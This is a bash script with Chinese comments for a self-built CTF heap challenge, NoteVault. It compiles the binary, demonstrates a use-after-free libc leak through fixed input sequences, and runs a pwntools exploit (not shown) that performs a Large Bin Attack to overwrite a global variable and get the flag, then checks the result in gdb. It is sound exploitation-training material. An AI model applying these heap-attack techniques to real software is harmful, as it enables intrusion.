#!/usr/bin/env bash
# 复现 B：编译自建 CTF 题 NoteVault，演示正常流程 / UAF 泄露，并用 pwntools exp 端到端拿 flag
# 用法：bash src/run_challenge.sh
set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
ASSETS="$ROOT/assets"
mkdir -p "$ASSETS"
CHAL_DIR="$HERE/challenge"

run() { echo "\$ $*"; "$@"; }

# ---------------------------------------------------------------- 编译
{
  echo "################ 复现 B：自建 CTF 题 NoteVault（Large Bin Attack）################"
  echo
  echo "### 0. 环境"
  run bash -c 'ldd --version | head -1'
  run bash -c 'gcc --version | head -1'
  run bash -c 'python3 -c "import pwn; print(\"pwntools\", pwn.__file__)"'
  echo
  echo "### 1. 编译题目（-no-pie，便于定位全局变量 vip_score）"
  run make -C "$CHAL_DIR" clean
  run make -C "$CHAL_DIR"
  echo
  echo "### 2. 侦察：二进制类型与目标变量地址"
  run file "$CHAL_DIR/challenge"
  run bash -c "nm '$CHAL_DIR/challenge' | grep -E 'vip_score'"
  run bash -c "readelf -h '$CHAL_DIR/challenge' | grep -E 'Type:|Entry'"
  echo
  echo "### 3. flag.txt 内容（供与 exp 输出交叉验证）"
  run bash -c "cat '$CHAL_DIR/flag.txt'"
} 2>&1 | tee "$ASSETS/run_challenge_build.log"

# ---------------------------------------------------------------- 正常流程演示
DEMO_INPUT='1\n0\n32\n12\nhello world!1\n1\n1064\n4\nAAAA4\n0\n5\n6\n'
{
  echo "################ 题目功能演示（正常流程，未利用漏洞）################"
  echo
  echo "### 送入的按键序列（add 0 -> add 1 -> show 0 -> vip center -> exit）："
  echo "1 0 32 12 'hello world!' | 1 1 1064 4 'AAAA' | 4 0 | 5 | 6"
  echo
  echo "### 运行"
  echo "\$ printf '...' | ./challenge"
  cd "$CHAL_DIR" || exit 1
  printf '%b' "$DEMO_INPUT" | ./challenge
  echo "[exit code: $?]"
} 2>&1 | tee "$ASSETS/run_challenge_manual.log"

# ---------------------------------------------------------------- UAF 泄露演示
UAF_INPUT='1\n0\n1064\n8\nAAAAAAAA1\n1\n24\n4\nBBBB3\n0\n4\n0\n6\n'
{
  echo "################ UAF 漏洞演示（delete 后 show 仍能读到 unsorted bin 指针）################"
  echo
  echo "### 按键序列：add(0, 0x428) -> add(1, 0x18 guard) -> delete(0) -> show(0) -> exit"
  echo "1 0 1064 8 'AAAAAAAA' | 1 1 24 4 'BBBB' | 3 0 | 4 0 | 6"
  echo "### 预期：被 free 的 p1 的 fd/bk 指向 libc 中的 unsorted bin 头（UAF read 泄露 libc）"
  echo
  echo "\$ printf '...' | ./challenge"
  cd "$CHAL_DIR" || exit 1
  printf '%b' "$UAF_INPUT" | ./challenge
  echo "[exit code(program): $?]"
} 2>&1 | tee "$ASSETS/run_challenge_uaf.log"

# ---------------------------------------------------------------- exp 端到端
{
  echo "################ pwntools exp 端到端攻击（Large Bin Attack -> 覆盖 vip_score -> flag）################"
  echo
  cd "$HERE/exp" || exit 1
  run python3 -W ignore::BytesWarning exp.py --record-input "$ASSETS/challenge_exp_input.bin"
  echo "[exit code: $?]"
} 2>&1 | tee "$ASSETS/run_exp.log"

# ---------------------------------------------------------------- gdb 观察 win 变量
{
  echo "################ gdb 断在 check_vip()：观察 vip_score 被 large bin attack 改写 ################"
  echo
  echo "### 输入来源：${ASSETS}/challenge_exp_input.bin（exp.py --record-input 记录的真实发送字节）"
  echo "### 说明：gdb 默认关闭 ASLR，重放时地址与 exp 那一次不同；"
  echo "###       被写入 p1->fd/bk 的旧地址在 smallest 分支中不会被解引用，因此攻击仍然成立。"
  echo
  cd "$CHAL_DIR" || exit 1
  echo "\$ gdb -q -batch -x gdb/challenge_vip.gdb ./challenge"
  gdb -q -batch -x "$ROOT/gdb/challenge_vip.gdb" ./challenge
  echo "[exit code: $?]"
} 2>&1 | tee "$ASSETS/run_gdb_challenge.log"

echo
echo "日志已写入:"
echo "  $ASSETS/run_challenge_build.log"
echo "  $ASSETS/run_challenge_manual.log"
echo "  $ASSETS/run_challenge_uaf.log"
echo "  $ASSETS/run_exp.log"
echo "  $ASSETS/run_gdb_challenge.log"
